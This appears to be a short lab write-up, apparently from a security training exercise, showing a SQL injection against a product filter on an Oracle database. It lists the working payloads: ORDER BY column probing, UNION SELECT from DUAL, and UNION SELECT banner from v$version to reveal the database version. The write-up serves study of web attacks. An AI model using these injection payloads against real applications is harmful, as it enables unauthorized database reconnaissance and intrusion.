# SQL Injection in Product Filter – Database Version

**Objective:** Retrieve the database version using SQL Injection.

### 1. Determine Number of Columns
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
```
**Result:** `ORDER BY 3` causes an error. Therefore, there are **2 columns**.

### 2. Identify Data Types
```sql
' UNION SELECT 'a', 'a' FROM DUAL--
```
**Result:** Both columns accept string values. (`DUAL` is Oracle-specific.)

### 3. Retrieve Database Version
```sql
' UNION SELECT banner, NULL FROM v$version--
```
**Result:** Successfully displayed Oracle database version information.

### Key Takeaways
- `ORDER BY` – Find column count.
- `UNION SELECT` – Identify compatible data types.
- `v$version` – Retrieve Oracle database version.
<img width="1366" height="720" alt="image" src="https://github.com/user-attachments/assets/55621ffd-d023-4649-abb3-fff0e3263e5b" />
<img width="1920" height="1032" alt="image" src="https://github.com/user-attachments/assets/01518345-ab25-4ace-96f6-d7b7f7f21c43" />

